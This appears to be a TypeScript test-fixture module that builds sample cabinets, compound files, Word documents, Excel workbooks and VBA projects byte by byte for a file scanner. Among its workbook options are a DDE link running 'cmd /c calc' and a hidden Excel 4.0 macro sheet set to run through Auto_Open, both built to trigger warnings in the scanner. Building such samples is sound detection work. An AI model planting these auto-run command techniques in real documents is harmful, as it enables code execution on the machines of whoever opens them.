    const one = [short, afterShort, ...new Array(10).fill(long), beforeShort, short];
    const two = [afterShort, ...new Array(11).fill(long)];
    const packets = (blocks: number[]) => blocks.map((b) => [b]);
    // Each adds a quarter of itself and of the one before: 12,416 samples by the end of the first page of sound. The last
    // page's position cuts the rest to half a second.
    return bytes(page(2, 0, [identification]), page(0, 0, [comments, vorbisSetupPacket()]), page(0, 12416, packets(one)), page(4, 24000, packets(two)));
}

/**
 * Raw Deflate (RFC 1951) in one block with the fixed codes, from literal bytes and back-references given as
 * [length, distance]: a back-reference can reach into what came before this data (`before` bytes of it), as MSZIP's
 * blocks do. Written by hand, not by zlib, so the bytes are the same everywhere.
 */
function fixedDeflate(ops: (number | [number, number])[]): number[] {
    const out: number[] = [];
    let bits = 0;
    let count = 0;
    const put = (value: number, n: number) => {
        for (let i = 0; i < n; i++) {
            bits |= ((value >> i) & 1) << count++;
            if (count === 8) {
                out.push(bits);
                bits = 0;
                count = 0;
            }
        }
    };
    // Huffman codes go most significant bit first.
    const code = (value: number, n: number) => put(Number.parseInt(value.toString(2).padStart(n, '0').split('').reverse().join(''), 2), n);
    const symbol = (s: number) => (s < 144 ? code(0x30 + s, 8) : s < 256 ? code(0x190 + s - 144, 9) : s < 280 ? code(s - 256, 7) : code(0xc0 + s - 280, 8));
    const LENGTHS = [3, 4, 5, 6, 7, 8, 9, 10, 11, 13, 15, 17, 19, 23, 27, 31, 35, 43, 51, 59, 67, 83, 99, 115, 131, 163, 195, 227, 258];
    const LENGTH_BITS = [0, 0, 0, 0, 0, 0, 0, 0, 1, 1, 1, 1, 2, 2, 2, 2, 3, 3, 3, 3, 4, 4, 4, 4, 5, 5, 5, 5, 0];
    const DISTANCES = [1, 2, 3, 4, 5, 7, 9, 13, 17, 25, 33, 49, 65, 97, 129, 193, 257, 385, 513, 769, 1025, 1537, 2049, 3073, 4097, 6145, 8193, 12289, 16385, 24577];
    const DISTANCE_BITS = [0, 0, 0, 0, 1, 1, 2, 2, 3, 3, 4, 4, 5, 5, 6, 6, 7, 7, 8, 8, 9, 9, 10, 10, 11, 11, 12, 12, 13, 13];
    put(1, 1);
    put(1, 2);
    for (const op of ops) {
        if (typeof op === 'number') {
            symbol(op);
            continue;
        }
        const [length, distance] = op;
        const l = LENGTHS.findLastIndex((v) => v <= length);
        symbol(257 + l);
        put(length - LENGTHS[l], LENGTH_BITS[l]);
        const d = DISTANCES.findLastIndex((v) => v <= distance);
        code(d, 5);
        put(distance - DISTANCES[d], DISTANCE_BITS[d]);
    }
    symbol(256);
    if (count) out.push(bits);
    return out;
}

/** A cabinet data block's checksum (Microsoft's CSUMCompute): its data, then its two sizes, 4 bytes at a time, XORed. */
function cabSum(bytes: number[], seed = 0): number {
    let sum = seed;
    const whole = bytes.length & ~3;
    for (let i = 0; i < whole; i += 4) sum ^= bytes[i] | (bytes[i + 1] << 8) | (bytes[i + 2] << 16) | (bytes[i + 3] << 24);
    let rest = 0;
    for (let i = whole; i < bytes.length; i++) rest = (rest << 8) | bytes[i];
    return (sum ^ rest) >>> 0;
}

/**
 * A Microsoft cabinet of three files in two folders. The first folder isn't compressed and holds readme.txt. The
 * second is MSZIP, in two blocks: the first unpacks to a full 32 KB (data\one.txt, a sentence again and again, and
 * the start of data\two.txt), and the second finishes two.txt with a back-reference reaching into the first block.
 * Every block has its checksum. `signed` sets aside 20 bytes in the header saying where a signature is, and puts one
 * (the sample Authenticode) after the cabinet. `short` makes one.txt the sentence once, so the first block is 32 bytes,
 * not 32 KB: what no real cabinet does, and where programs differ on what the second block reaches back into.
 */
export function cabinet({ signed = false, short = false }: { signed?: boolean; short?: boolean } = {}): Uint8Array {
    const readme = text('Chimera sample cabinet.\r\n');
    const sentence = text('The first file in MSZIP. ');
    const twoStart = text('Twice: ');
    const oneLength = short ? sentence.length : 32768 - twoStart.length;
    const one = Array.from({ length: oneLength }, (_, i) => sentence[i % sentence.length]);
    // one.txt: the sentence, then copies of what came before, 258 bytes at most each.
    const ops: (number | [number, number])[] = [...sentence];
    for (let left = oneLength - sentence.length; left > 0; left -= Math.min(258, left)) ops.push([Math.min(258, left), sentence.length]);
    const block1 = [...text('CK'), ...fixedDeflate([...ops, ...twoStart])];
    // two.txt ends with a copy of the sentence from where it starts in one.txt, 43 bytes before the second block.
    const reach = oneLength + twoStart.length - Math.floor((oneLength - sentence.length) / sentence.length) * sentence.length;
    const block2 = [...text('CK'), ...fixedDeflate([[sentence.length, reach]])];
    const blocks = [
        { folder: 0, packed: readme, size: readme.length },
        { folder: 1, packed: block1, size: oneLength + twoStart.length },
        { folder: 1, packed: block2, size: sentence.length },
    ];
    const files = [
        { name: 'readme.txt', size: readme.length, offset: 0, folder: 0 },
        { name: 'data\\one.txt', size: one.length, offset: 0, folder: 1 },
        { name: 'data\\two.txt', size: twoStart.length + sentence.length, offset: one.length, folder: 1 },
    ];
    const reserve = signed ? 20 : 0;
    const headerSize = 36 + (signed ? 4 + reserve : 0);
    const foldersAt = headerSize;
    const filesAt = foldersAt + 2 * 8;
    // 1997-04-23 14:02:10.
    const [date, time] = [(17 << 9) | (4 << 5) | 23, (14 << 11) | (2 << 5) | 5];
    const fileBytes = files.flatMap((f) => [...u32(f.size), ...u32(f.offset), ...u16(f.folder), ...u16(date), ...u16(time), ...u16(0x20), ...text(f.name), 0]);
    let at = filesAt + fileBytes.length;
    const dataAt = [at, 0];
    const blockBytes = blocks.flatMap((k, i) => {
        if (i === 1) dataAt[1] = at;
        const sizes = [...u16(k.packed.length), ...u16(k.size)];
        at += 8 + k.packed.length;
        return [...u32(cabSum(sizes, cabSum(Array.from(k.packed)))), ...sizes, ...Array.from(k.packed)];
    });
    const size = at;
    const signature = signed ? Array.from(authenticode()) : [];
    const header = [
        ...text('MSCF'),
        ...u32(0),
        ...u32(size),
        ...u32(0),
        ...u32(filesAt),
        ...u32(0),
        3,
        1,
        ...u16(2),
        ...u16(files.length),
        ...u16(signed ? 4 : 0),
        ...u16(0x1997),
        ...u16(0),
        ...(signed ? [...u16(reserve), 0, 0, ...u16(0), ...u16(16), ...u32(size), ...u32(signature.length), ...u32(0), ...u32(0)] : []),
    ];
    const folders = [...u32(dataAt[0]), ...u16(1), ...u16(0), ...u32(dataAt[1]), ...u16(2), ...u16(1)];
    return bytes(header, folders, fileBytes, blockBytes, signature);
}

/**
 * A cabinet of one file in one folder in LZX or Quantum: 40,000 bytes, so a second block goes on from the first. Text,
 * CALL instructions for LZX to translate, and repeats near and far; LZX's has all three kinds of block.
 */
export function packedCabinet(method: 'LZX' | 'Quantum'): Uint8Array {
    const sentence = [...text(`The same words again, in ${method}. `)];
    /** A program's CALLs to one place, as LZX packs them: all the same, whatever each was before. */
    const calls = Array.from({ length: 20 }, () => [0xe8, ...u32(20_000)]).flat();
    const start = [...sentence, ...calls];
    let steps: LzxStep[] = [...start];
    const size = () => steps.reduce<number>((n, s) => n + (typeof s === 'number' ? 1 : s[0]), 0);
    steps.push([3, start.length], [4, start.length], [5, start.length]);
    while (size() + 250 < 32768) steps.push([250, start.length]);
    steps.push([32768 - size(), 1000]);
    const first = steps;
    steps = [[200, 32768], ...text(' Then '), [6, 2], [40, 32000]];
    while (size() + 200 <= 7000) steps.push([200, 500]);
    steps.push([7000 - size(), 499]);
    const second = steps;
    const last = Array.from({ length: 232 }, (_, i) => (i * 7) & 255);
    const unpacked = unpackSteps([{ steps: first }, { steps: second }, { steps: last }]);
    const packed =
        method === 'LZX'
            ? packLzx(
                  [
                      { kind: 'verbatim', steps: first },
                      { kind: 'aligned', steps: second },
                      { kind: 'uncompressed', steps: last, recent: [1, 1, 1] },
                  ],
                  { translation: 40_000 }
              )
            : packQuantum([...first, ...second, ...last] as QuantumStep[]);
    const name = [...text('words.bin'), 0];
    const [date, time] = [(17 << 9) | (4 << 5) | 23, (14 << 11) | (2 << 5) | 5];
    const filesAt = 36 + 8;
    const dataAt = filesAt + 16 + name.length;
    const sizes = [32768, unpacked.length - 32768];
    const blocks = packed.flatMap((p, i) => {
        const head = [...u16(p.length), ...u16(sizes[i])];
        return [...u32(cabSum(head, cabSum(Array.from(p)))), ...head, ...p];
    });
    return bytes(
        text('MSCF'), u32(0), u32(dataAt + blocks.length), u32(0), u32(filesAt), u32(0), [3, 1], u16(1), u16(1), u16(0), u16(0x1997), u16(0),
        u32(dataAt), u16(packed.length), u16(method === 'LZX' ? 0x1503 : 0x1572),
        u32(unpacked.length), u32(0), u16(0), u16(date), u16(time), u16(0x20), name,
        blocks
    ); // prettier-ignore
}

/** A stream (with data) or a storage (with what's in it) for compoundFile. */
export interface CompoundItem {
    name: string;
    data?: Uint8Array;
    items?: CompoundItem[];
}

/**
 * A compound file (version 3, 512-byte sectors) holding `items`, laid out as Windows lays one out: the FAT's sectors
 * first, then the directory, the mini FAT, the mini stream (the streams under 4,096 bytes, in 64-byte mini sectors),
 * then the larger streams. Each storage's children hang to the right of the first, a tree only one deep in each.
 */
export function compoundFile(items: CompoundItem[], rootClass: number[] = []): Uint8Array {
    const SECTOR = 512;
    const END = 0xfffffffe;
    const NONE = 0xffffffff;
    const entries: { name: string; type: number; data?: Uint8Array; child: number; right: number; start: number; size: number }[] = [
        { name: 'Root Entry', type: 5, child: NONE, right: NONE, start: END, size: 0 },
    ];
    const add = (list: CompoundItem[]): number => {
        const indexes = list.map((item) => entries.push({ name: item.name, type: item.data ? 2 : 1, data: item.data, child: NONE, right: NONE, start: END, size: item.data?.length ?? 0 }) - 1);
        list.forEach((item, i) => {
            if (i + 1 < indexes.length) entries[indexes[i]].right = indexes[i + 1];
            if (item.items) entries[indexes[i]].child = add(item.items);
        });
        return indexes[0] ?? NONE;
    };
    entries[0].child = add(items);
    const sectorsFor = (n: number, unit: number) => Math.ceil(n / unit);

    // Mini sectors for the small streams.
    const small = entries.filter((e) => e.type === 2 && e.size && e.size < 4096);
    const miniFat: number[] = [];
    let mini = 0;
    for (const e of small) {
        const n = sectorsFor(e.size, 64);
        e.start = mini;
        for (let i = 0; i < n; i++) miniFat.push(i + 1 < n ? mini + i + 1 : END);
        mini += n;
    }
    const miniStream = new Uint8Array(mini * 64);
    for (const e of small) miniStream.set(e.data!, e.start * 64);
    entries[0].size = miniStream.length;

    const big = entries.filter((e) => e.type === 2 && e.size >= 4096);
    const dirSectors = sectorsFor(entries.length, 4);
    const miniFatSectors = sectorsFor(miniFat.length * 4, SECTOR);
    const rest = dirSectors + miniFatSectors + sectorsFor(miniStream.length, SECTOR) + big.reduce((n, e) => n + sectorsFor(e.size, SECTOR), 0);
    let fatSectors = 1;
    while (fatSectors * 128 < fatSectors + rest) fatSectors++;
    const fat: number[] = Array(fatSectors).fill(0xfffffffd);
    const chain = (n: number) => {
        const start = fat.length;
        for (let i = 0; i < n; i++) fat.push(i + 1 < n ? start + i + 1 : END);
        return n ? start : END;
    };
    const dirStart = chain(dirSectors);
    const miniFatStart = chain(miniFatSectors);
    entries[0].start = chain(sectorsFor(miniStream.length, SECTOR));
    for (const e of big) e.start = chain(sectorsFor(e.size, SECTOR));
    const total = fat.length;
    while (fat.length % 128) fat.push(NONE);

    const out = new Uint8Array(SECTOR * (1 + total));
    const v = new DataView(out.buffer);
    const at = (s: number) => SECTOR * (s + 1);
    out.set([0xd0, 0xcf, 0x11, 0xe0, 0xa1, 0xb1, 0x1a, 0xe1]);
    v.setUint16(24, 0x3e, true);
    v.setUint16(26, 3, true);
    v.setUint16(28, 0xfffe, true);
    v.setUint16(30, 9, true);
    v.setUint16(32, 6, true);
    v.setUint32(44, fatSectors, true);
    v.setUint32(48, dirStart, true);
    v.setUint32(56, 4096, true);
    v.setUint32(60, miniFatSectors ? miniFatStart : END, true);
    v.setUint32(64, miniFatSectors, true);
    v.setUint32(68, END, true);
    for (let i = 0; i < 109; i++) v.setUint32(76 + i * 4, i < fatSectors ? i : NONE, true);
    fat.forEach((n, i) => v.setUint32(at(Math.floor(i / 128)) + (i % 128) * 4, n, true));
    // The directory: 128 bytes an entry, unused ones with no siblings or child.
    for (let i = 0; i < dirSectors * 4; i++) {
        const o = at(dirStart) + i * 128;
        const e = entries[i];
        if (!e) {
            v.setUint32(o + 68, NONE, true);
            v.setUint32(o + 72, NONE, true);
            v.setUint32(o + 76, NONE, true);
            continue;
        }
        for (let c = 0; c < e.name.length; c++) v.setUint16(o + c * 2, e.name.charCodeAt(c), true);
        if (i === 0) out.set(rootClass, o + 80);
        v.setUint16(o + 64, (e.name.length + 1) * 2, true);
        out[o + 66] = e.type;
        out[o + 67] = 1;
        v.setUint32(o + 68, NONE, true);
        v.setUint32(o + 72, e.right, true);
        v.setUint32(o + 76, e.child, true);
        v.setUint32(o + 116, e.start, true);
        v.setUint32(o + 120, e.size, true);
    }
    miniFat.forEach((n, i) => v.setUint32(at(miniFatStart) + i * 4, n, true));
    for (let i = miniFat.length; i < miniFatSectors * 128; i++) v.setUint32(at(miniFatStart) + i * 4, NONE, true);
    out.set(miniStream, at(entries[0].start));
    for (const e of big) out.set(e.data!, at(e.start));
    return out;
}

/** 1997-04-23 14:02:10 UTC as a FILETIME's two halves. */
function sampleFileTime(): [number, number] {
    const steps = (BigInt(Date.UTC(1997, 3, 23, 14, 2, 10)) + 11644473600000n) * 10000n;
    return [Number(steps & 0xffffffffn), Number(steps >> 32n)];
}

/** A summary information stream: one set, its code page 1252, then a title, an author, a creation date and the program. */
export function summaryInformation(title: string, author: string, program: string): Uint8Array {
    const lpstr = (s: string) => {
        const t = [...text(s), 0];
        while (t.length % 4) t.push(0);
        return [...u16(30), 0, 0, ...u32(s.length + 1), ...t];
    };
    const [low, high] = sampleFileTime();
    const values: [number, number[]][] = [
        [1, [...u16(2), 0, 0, ...u16(1252), 0, 0]],
        [2, lpstr(title)],
        [4, lpstr(author)],
        [12, [...u16(64), 0, 0, ...u32(low), ...u32(high)]],
        [18, lpstr(program)],
    ];
    const index: number[] = [];
    const body: number[] = [];
    let offset = 8 + values.length * 8;
    for (const [id, value] of values) {
        index.push(...u32(id), ...u32(offset));
        body.push(...value);
        offset += value.length;
    }
    const set = [...u32(offset), ...u32(values.length), ...index, ...body];
    const fmtid = [0xe0, 0x85, 0x9f, 0xf2, 0xf9, 0x4f, 0x68, 0x10, 0xab, 0x91, 0x08, 0x00, 0x2b, 0x27, 0xb3, 0xd9];
    // Written on 32-bit Windows 4.0, no class ID.
    return bytes(u16(0xfffe), u16(0), u32(0x00020004), Array(16).fill(0), u32(1), fmtid, u32(48), set);
}

/** The text in the sample Word documents: two paragraphs, a field (its code, then its result), a tab and a page break. */
export const WORD_TEXT = ['Chimera sample document.\r', 'A field: \x13 PAGE \x141\x15, and a tab:\tdone.\x0c', 'The last paragraph.\r'];

/**
 * A Word 6.0 document, as WordPad and Word 6 save one: the WordDocument stream, its FIB (signature 0xA5DC, version
 * 101) then the text in one stretch from fcMin, padded to 4,608 bytes so it isn't kept in mini sectors; a CompObj
 * stream naming the program; summary information; and an embedded object's storage under ObjectPool.
 */
export function word6Document(objects: CompoundItem[] = [{ name: '_1234', items: [{ name: '\x01Ole', data: oleStream() }] }], lock?: OldLock): Uint8Array {
    const body = text(WORD_TEXT.join(''));
    // Where Word 6.0 starts the text: after the FIB, which ends at 0x252.
    const fcMin = 0x300;
    const stream = new Uint8Array(4608);
    const v = new DataView(stream.buffer);
    v.setUint16(0, 0xa5dc, true);
    v.setUint16(2, 101, true);
    v.setUint16(4, 0x6027, true);
    v.setUint16(6, 0x0409, true);
    v.setUint32(0x18, fcMin, true);
    v.setUint32(0x1c, fcMin + body.length, true);
    v.setUint32(0x20, stream.length, true);
    v.setInt32(0x34, body.length, true);
    stream.set(body, fcMin);
    const items = [
        { name: 'WordDocument', data: stream },
        { name: '\x01CompObj', data: compObj('Microsoft Word 6.0 Document', 'MSWordDoc', 'Word.Document.6', '{00020900-0000-0000-C000-000000000046}') },
        { name: '\x05SummaryInformation', data: summaryInformation('Chimera sample', 'Chimera', 'Microsoft Word 6.0') },
        { name: 'ObjectPool', items: objects },
    ];
    return compoundFile(lock ? lockWord(items, lock) : items);
}

/**
 * A Word 97 document: the WordDocument stream's FIB (signature 0xA5EC, version 193, its tables in 1Table) points to a
 * piece table there, and the text is in two pieces: the first in code page 1252 (the compressed bit set, its place
 * doubled), the rest in UTF-16. The first piece is bold, in Arial: a page of character formatting, the list of where
 * such pages are, and a font table say so ([MS-DOC] 2.9.33 ChpxFkp, 2.8.5 PlcBteChpx, 2.9.286 SttbfFfn). `lock` gives it
 * a password.
 */
export function word97Document(extra: CompoundItem[] = [], lock?: OldLock): Uint8Array {
    const [one, ...rest] = WORD_TEXT;
    const first = text(one);
    const second = Array.from(rest.join(''), (c) => u16(c.charCodeAt(0))).flat();
    const chars = one.length + rest.join('').length;
    const firstAt = 0x600;
    const secondAt = firstAt + first.length + (first.length & 1);
    const stream = new Uint8Array(4608);
    const v = new DataView(stream.buffer);
    v.setUint16(0, 0xa5ec, true);
    v.setUint16(2, 193, true);
    v.setUint16(0x0a, 0x0200, true);
    v.setUint16(32, 14, true);
    const lw = 34 + 14 * 2 + 2;
    v.setUint16(34 + 14 * 2, 22, true);
    v.setUint32(lw, stream.length, true);
    v.setInt32(lw + 12, chars, true);
    const fcLcb = lw + 22 * 4 + 2;
    v.setUint16(lw + 22 * 4, 93, true);
    stream.set(first, firstAt);
    stream.set(second, secondAt);
    // The piece table: its character positions (0, the end of the first piece, the end), then each piece's 8 bytes.
    const pieces = [...u32(0), ...u32(one.length), ...u32(chars), ...u16(0), ...u32(0x40000000 | (firstAt * 2)), ...u16(0), ...u16(0), ...u32(secondAt), ...u16(0)];
    const clx = [2, ...u32(pieces.length), ...pieces];
    // The first piece's character formatting, on the 512-byte page 5: one run, bold (sprmCFBold 0x0835, 1) in font 0
    // (sprmCRgFtc0 0x4A4F). The page ends with how many runs it has, and the run says where its properties are on it, halved.
    const page = 5 * 512;
    const chpx = [7, ...u16(0x0835), 1, ...u16(0x4a4f), ...u16(0)];
    const chpxAt = 0x1f0;
    stream.set([...u32(firstAt), ...u32(firstAt + first.length), chpxAt / 2], page);
    stream.set(chpx, page + chpxAt);
    stream[page + 511] = 1;
    // Where that page's runs are: their places in the stream, then the page's number.
    const bteChpx = [...u32(firstAt), ...u32(firstAt + first.length), ...u32(5)];
    // The fonts: one, Arial (an FFN: its size less 1, TrueType and sans serif, weight 400, then PANOSE, FONTSIGNATURE and its name).
    const ffn = [0x26, ...u16(400), 0, 0, ...Array(10).fill(0), ...Array(24).fill(0), ...Array.from('Arial\0', (c) => u16(c.charCodeAt(0))).flat()];
    const fonts = [...u16(1), ...u16(0), ffn.length, ...ffn];
    // How it's encrypted, when it's by RC4, comes first.
    const header = lock && !lock.xor ? lock.header : [];
    const table = [...header, ...clx, ...bteChpx, ...fonts];
    // Pairs 33 (the piece table), 12 (PlcfBteChpx) and 15 (SttbfFfn).
    for (const [i, at, size] of [
        [33, 0, clx.length],
        [12, clx.length, bteChpx.length],
        [15, clx.length + bteChpx.length, fonts.length],
    ]) {
        v.setUint32(fcLcb + i * 8, header.length + at, true);
        v.setUint32(fcLcb + i * 8 + 4, size, true);
    }
    const items = [
        { name: 'WordDocument', data: stream },
        { name: '1Table', data: Uint8Array.from(table) },
        { name: '\x05SummaryInformation', data: summaryInformation('Chimera sample', 'Chimera', 'Microsoft Word 8.0') },
        ...extra,
    ];
    return compoundFile(lock ? lockWord(items, lock) : items);
}

/** What the sample workbook's sheet holds, cell by cell, as the table shows it. */
export const WORKBOOK_CELLS: Record<string, string> = {
    A1: 'Name',
    B1: 'Chimera',
    C1: 'Größe',
    D1: 'Ω sample',
    A2: '1.5',
    B2: '42',
    C2: '2003-05-04',
    A3: 'TRUE',
    B3: '#DIV/0!',
    C3: '3',
};

/** What the sample workbook can have besides: each makes a warning. */
export interface WorkbookOptions {
    /** A password: what follows the record that says how is encrypted. */
    lock?: OldLock;
    /** A hidden Excel 4.0 macro sheet, run on opening by an Auto_Open name. */
    macroSheet?: boolean;
    /** A link to data from another program (DDE): `cmd`, about `/c calc`. */
    dde?: boolean;
    /** The last record says it's longer than what's left of the stream. */
    cutShort?: boolean;
    /** The sheet's EOF record is left out. */
    noEnd?: boolean;
    /** More records: in the workbook's settings, among the sheet's cells and the macro sheet's, and more sheets with theirs. */
    settings?: readonly number[];
    cells?: readonly number[];
    macros?: readonly number[];
    /** How the macro sheet is hidden: 1 as it usually is, 2 so that only a macro can show it. */
    macroHidden?: number;
    /** Rows the sheet says it has, when there are more than 3. */
    rows?: number;
    sheets?: { name: string; records: readonly number[] }[];
}

/**
 * The sample workbook with formulas of each kind: one that three cells share, one that's an array, one that gives text,
 * a list of values, a name, and a cell of another sheet.
 */
export function formulasWorkbook(): Uint8Array {
    return excelWorkbook({
        settings: [...biff.own(2), ...biff.references([0, 1, 1]), ...biff.name('Rate', [0x3a, ...biff.w16(0, 0, 0)])],
        rows: 6,
        cells: [
            // =A4*Rate, for each row.
            ...biff.cell.number(3, 0, 10),
            ...biff.cell.shares(3, 1, 2.5, 3, 1),
            ...biff.shared(3, 5, 1, 1, [...biff.ptg.off(0, 0xff), ...biff.ptg.name(1), ...biff.ptg.times]),
            ...biff.cell.formula(3, 2, 60, biff.formula([...biff.ptg.range(3, 5, 0, 0), ...biff.ptg.sum])),
            ...biff.cell.number(4, 0, 20),
            ...biff.cell.shares(4, 1, 5, 3, 1),
            ...biff.cell.formula(4, 2, 350, biff.shares(4, 2)),
            ...biff.array(4, 4, 2, 2, [...biff.ptg.range(3, 5, 0, 0, 0x65), ...biff.ptg.range(3, 5, 1, 1, 0x65), ...biff.ptg.times, ...biff.ptg.funcOf(1, 4)]),
            ...biff.cell.number(5, 0, 30),
            ...biff.cell.shares(5, 1, 7.5, 3, 1),
            ...biff.cell.formulaText(5, 2, '0.25 each', biff.formula([...biff.ptg.sheet(0, 0, 0), ...biff.ptg.text(' each'), ...biff.ptg.join])),
            ...biff.cell.formula(5, 3, 10, biff.formula([...biff.ptg.array, ...biff.ptg.funcOf(1, 4)], [1, ...biff.w16(1), ...[1, 2, 3, 4].flatMap((v) => [1, ...biff.wf64(v)])])),
        ],
        sheets: [{ name: 'Rates', records: [...biff.rec(512, biff.w32(0, 1), biff.w16(0, 1, 0)), ...biff.cell.number(0, 0, 0.25)] }],
    });
}

/**
 * An Excel 97 workbook ([MS-XLS], BIFF8) in a compound file's Workbook stream: the workbook's settings (a font, a number
 * format, cell formats, the sheets, the shared strings, two in UTF-16), then a sheet with text, numbers (one as RK),
 * a date, TRUE, an error and a formula.
 */
export function excelWorkbook(options: WorkbookOptions = {}): Uint8Array {
    const record = (type: number, ...body: number[][]) => {
        const data = body.flat();
        return [...u16(type), ...u16(data.length), ...data];
    };
    const f64 = (v: number) => Array.from(new Uint8Array(new Float64Array([v]).buffer));
    /** Characters as BIFF8 keeps them: a byte that says 1 or 2 bytes each, then them. */
    const chars = (s: string) => (/[^\0-\xff]/.test(s) ? [1, ...Array.from(s, (c) => u16(c.charCodeAt(0))).flat()] : [0, ...Array.from(s, (c) => c.charCodeAt(0))]);
    const short = (s: string) => [s.length, ...chars(s)];
    const long = (s: string) => [...u16(s.length), ...chars(s)];
    const bof = (kind: number) => record(0x0809, u16(0x0600), u16(kind), u16(0x0dbb), u16(0x07cc), u32(0x000100c1), u32(0x00000406));
    const EOF = record(0x000a);
    const xf = (font: number, format: number, flags: number) => record(0x00e0, u16(font), u16(format), u16(flags), [0x20, 0, 0, 0], u32(0), u32(0), u16(0x20c0));
    const strings = ['Name', 'Chimera', 'Größe', 'Ω sample'];
    const sheets = [
        { name: 'Sheet1', hidden: 0, kind: 0 },
        ...(options.macroSheet ? [{ name: 'Macro1', hidden: options.macroHidden ?? 1, kind: 1 }] : []),
        ...(options.sheets ?? []).map((s) => ({ name: s.name, hidden: 0, kind: 0 })),
    ];
    const head = [
        ...bof(0x0005),
        ...(options.lock ? record(0x002f, filePassOf(options.lock)) : []),
        ...record(0x0042, u16(1200)),
        ...record(0x0022, u16(0)),
        ...record(0x0031, u16(200), u16(0), u16(0x7fff), u16(400), u16(0), [0, 2, 0, 0], short('Arial')),
        ...record(0x041e, u16(164), long('yyyy-mm-dd')),
        ...xf(0, 0, 0xfff5),
        ...xf(0, 0, 0x0001),
        ...xf(0, 164, 0x0001),
    ];
    const tail = [
        ...(options.dde ? [...record(0x01ae, u16(0), u16(11), chars('cmd\x03/c calc')), ...record(0x0023, u16(0x0002), u32(0), short('calc'))] : []),
        ...(options.settings ?? []),
        // Auto_Open is built-in name 1, kept as that one character.
        ...(options.macroSheet ? record(0x0018, u16(0x0020), [0, 1], u16(0), u16(0), u16(0), [0, 0, 0, 0], [0, 1]) : []),
        ...record(0x00fc, u32(strings.length), u32(strings.length), ...strings.map(long)),
        ...EOF,
    ];
    const listed = (at: number[]) => sheets.flatMap((s, i) => record(0x0085, u32(at[i]), [s.hidden, s.kind], short(s.name)));
    const globals = head.length + listed(sheets.map(() => 0)).length + tail.length;
    const cell = (row: number, col: number, format: number) => [...u16(row), ...u16(col), ...u16(format)];
    const sheet = [
        ...bof(0x0010),
        ...record(0x0200, u32(0), u32(options.rows ?? 3), u16(0), u16(4), u16(0)),
        ...[0, 1, 2].flatMap((r) => record(0x0208, u16(r), u16(0), u16(4), u16(0x00ff), u16(0), u16(0), u16(0x0100), u16(0x000f))),
        ...strings.flatMap((_, i) => record(0x00fd, cell(0, i, 1), u32(i))),
        ...record(0x0203, cell(1, 0, 1), f64(1.5)),
        ...record(0x027e, cell(1, 1, 1), u32((42 << 2) | 2)),
        ...record(0x0203, cell(1, 2, 2), f64(37745)),
        ...record(0x0205, cell(2, 0, 1), [1, 0]),
        ...record(0x0205, cell(2, 1, 1), [0x07, 1]),
        // =1+2, worked out to 3: two whole numbers (PtgInt) and an addition (PtgAdd).
        ...record(0x0006, cell(2, 2, 1), f64(3), u16(0), u32(0), u16(7), [0x1e, ...u16(1), 0x1e, ...u16(2), 0x03]),
        ...(options.cells ?? []),
        ...(options.noEnd ? [] : EOF),
    ];
    const parts = [sheet, ...(options.macroSheet ? [[...bof(0x0040), ...(options.macros ?? []), ...EOF]] : []), ...(options.sheets ?? []).map((s) => [...bof(0x0010), ...s.records, ...EOF])];
    const starts = parts.map((_, i) => globals + parts.slice(0, i).reduce((sum, p) => sum + p.length, 0));
    const stream = [...head, ...listed(starts), ...tail, ...parts.flat()];
    // A record that says it's 16 bytes longer than it is.
    if (options.cutShort) stream.push(...u16(0x0203), ...u16(30), ...cell(3, 0, 1));
    const items = [
        { name: 'Workbook', data: Uint8Array.from(stream) },
        { name: '\x05SummaryInformation', data: summaryInformation('Chimera sample', 'Chimera', 'Microsoft Excel') },
    ];
    return compoundFile(options.lock ? lockWorkbook(items, options.lock) : items);
}

/**
 * VBA's compression ([MS-OVBA] 2.4.1): a byte 1, then for each 4,096 bytes a chunk, its header (its size less 3, the
 * signature 3, compressed) and groups of eight tokens after a flag byte, each the longest copy of what came before in
 * the chunk (3 bytes or more), or a byte as it is.
 */
export function vbaCompress(data: Uint8Array): Uint8Array {
    const out = [1];
    for (let start = 0; start < data.length; start += 4096) {
        const end = Math.min(data.length, start + 4096);
        const chunk: number[] = [];
        let pos = start;
        while (pos < end) {
            const flagAt = chunk.push(0) - 1;
            for (let bit = 0; bit < 8 && pos < end; bit++) {
                const done = pos - start;
                let bits = 4;
                while (1 << bits < done) bits++;
                const most = Math.min((0xffff >> bits) + 3, end - pos);
                let best = 0;
                let from = 0;
                for (let c = pos - 1; c >= Math.max(start, pos - (1 << bits)); c--) {
                    let n = 0;
                    while (n < most && data[c + n] === data[pos + n]) n++;
                    if (n > best) [best, from] = [n, c];
                }
                if (best >= 3) {
                    chunk[flagAt] |= 1 << bit;
                    chunk.push(...u16(((pos - from - 1) << (16 - bits)) | (best - 3)));
                    pos += best;
                } else chunk.push(data[pos++]);
            }
        }
        out.push(...u16(0xb000 | (chunk.length + 2 - 3)), ...chunk);
    }
    return Uint8Array.from(out);
}

/** A VBA module for vbaProject: its name, whether it's procedural (a .bas) or a document's (a .cls), and its source. */
export interface VbaModuleSample {
    name: string;
    procedural: boolean;
    source: string;
}

/**
 * A VBA project's storage and the PROJECT stream beside it ([MS-OVBA] 2.3): the dir stream (the project's code page
 * 1252, its name, a reference to OLE Automation, and each module), _VBA_PROJECT (version 0xFFFF: no compiled code, so
 * Office compiles the source), and each module's stream, 16 bytes standing in for compiled code before its source.
 * `shown` lists the modules the PROJECT stream names, for the VBA editor (all of them unless it's given).
 */
export function vbaProject(modules: VbaModuleSample[], shown = modules.map((m) => m.name)): CompoundItem[] {
    const record = (id: number, data: number[] = []) => [...u16(id), ...u32(data.length), ...data];
    const utf16 = (s: string) => Array.from(s, (c) => u16(c.charCodeAt(0))).flat();
    const library = text('*\\G{00020430-0000-0000-C000-000000000046}#2.0#0#C:\\Windows\\System32\\stdole2.tlb#OLE Automation');
    const dir = [
        ...record(0x0001, u32(1)),
        ...record(0x0002, u32(0x409)),
        ...record(0x0014, u32(0x409)),
        ...record(0x0003, u16(1252)),
        ...record(0x0004, text('VBAProject')),
        ...record(0x0005),
        ...record(0x0040),
        ...record(0x0006),
        ...record(0x003d),
        ...record(0x0007, u32(0)),
        ...record(0x0008, u32(0)),
        // The version: its size field is a reserved 4, and 6 bytes follow.
        ...u16(0x0009),
        ...u32(4),
        ...u32(1),
        ...u16(0),
        ...record(0x000c),
        ...record(0x003c),
        ...record(0x0016, text('stdole')),
        ...record(0x003e, utf16('stdole')),
        ...record(0x000d, [...u32(library.length), ...library, ...u32(0), ...u16(0)]),
        ...record(0x000f, u16(modules.length)),
        ...record(0x0013, u16(0xffff)),
        ...modules.flatMap((m) => [
            ...record(0x0019, text(m.name)),
